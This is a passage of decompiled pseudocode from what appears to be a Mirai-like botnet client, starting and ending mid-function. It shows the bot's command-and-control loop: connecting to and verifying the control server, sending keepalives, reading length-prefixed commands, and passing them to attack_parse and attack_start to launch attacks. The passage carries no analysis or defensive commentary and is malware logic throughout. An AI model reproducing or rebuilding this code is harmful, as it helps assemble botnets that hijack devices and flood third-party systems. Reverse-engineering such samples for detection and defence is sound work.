          uVar11 = *puVar4;
          *pcVar5 = '\x01';
          connect(uVar11,psVar1,0x10);
        }
      }
      if (*pcVar5 == '\0') {
        uVar11 = *puVar3;
        local_11c.fds_bits[uVar11 >> 5] = local_11c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      else {
        uVar11 = *puVar3;
        local_19c.fds_bits[uVar11 >> 5] = local_19c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      uVar12 = *puVar2;
      if ((int)uVar11 < (int)uVar12) {
        uVar11 = uVar12;
      }
      local_48.tv_sec = 10;
      local_48.tv_usec = 0;
      iVar8 = select(uVar11 + 1,&local_11c,&local_19c,(fd_set *)0x0,&local_48);
    } while (iVar8 == -1);
    if (iVar8 == 0) {
      local_2a[0] = 0;
      iVar8 = rand();
      if (iVar8 + ((int)((ulonglong)((longlong)DAT_0000eeb4 * (longlong)iVar8) >> 0x20) -
                  (iVar8 >> 0x1f)) * -6 == 0) {
        send(*puVar3,local_2a,2,0x4000);
      }
    }
    if (*pcVar5 == '\0') goto LAB_0000ebc8;
    uVar11 = *puVar3;
    iVar8 = local_19c.fds_bits[uVar11 >> 5];
    *DAT_0000eeac = '\0';
    puVar4 = DAT_0000eea8;
    if ((iVar8 >> (uVar11 & 0x1f) & 1U) == 0) break;
    local_38 = 4;
    local_34 = 0;
    iVar8 = getsockopt(uVar11,1,4,&local_34,&local_38);
    if (iVar8 == 0 && local_34 == 0) {
      cVar6 = util_strlen(auStack_7c);
      util_local_addr();
      if (cVar6 != '\0') {
        main_verify_cnc(auStack_7c,cVar6);
      }
    }
    else {
      close(*puVar4);
      *puVar4 = 0xffffffff;
      iVar8 = rand();
      sleep(iVar8 + ((int)((longlong)DAT_0000eeb0 * (longlong)iVar8 >> 0x22) - (iVar8 >> 0x1f)) *
                    -10 + 1);
    }
  }
  goto LAB_0000ed7c;
LAB_0000ebc8:
  uVar11 = *puVar3;
  if ((uVar11 == 0xffffffff) || ((local_11c.fds_bits[uVar11 >> 5] >> (uVar11 & 0x1f) & 1U) == 0))
  goto LAB_0000e9d0;
  piVar13 = __GI___errno_location();
  puVar4 = DAT_0000eea8;
  *piVar13 = 0;
  sVar14 = recv(*puVar4,local_2a,2,0x4002);
  if (sVar14 == -1) {
    if (*piVar13 == 4 || *piVar13 == 0xb) goto LAB_0000e9d0;
    teardown_connection();
  }
  else if (sVar14 == 0) goto LAB_0000ed7c;
  if (local_2a[0] == 0) {
    recv(*puVar3,local_2a,2,0x4000);
    goto LAB_0000e9d0;
  }
  uVar11 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
  local_2a[0] = (ushort)uVar11;
  if (0x400 < uVar11) {
    close(*puVar3);
    *puVar3 = 0xffffffff;
    goto LAB_0000e9d0;
  }
  *piVar13 = 0;
  sVar14 = recv(*puVar3,auStack_59c,uVar11,0x4002);
  if (sVar14 == -1) {
    if (*piVar13 == 4 || *piVar13 == 0xb) goto LAB_0000e9d0;
    teardown_connection();
  }
  else if (sVar14 == 0) goto LAB_0000ed7c;
  recv(*puVar3,local_2a,2,0x4000);
  uVar11 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
  local_2a[0] = (ushort)uVar11;
  sVar14 = recv(*puVar3,auStack_59c,uVar11,0x4000);
  if (local_2a[0] == 0) goto LAB_0000e9d0;
  if (0 < sVar14) {
    iVar8 = attack_parse(auStack_59c,local_2a[0],&local_5c);
    if (iVar8 == 0) {
      attack_start(local_5c,local_58,local_57,local_54,local_50,local_4c);
      free(local_54);
    }
    goto LAB_0000e9d0;
  }
LAB_0000ed7c:
  teardown_connection();
  goto LAB_0000e9d0;
}
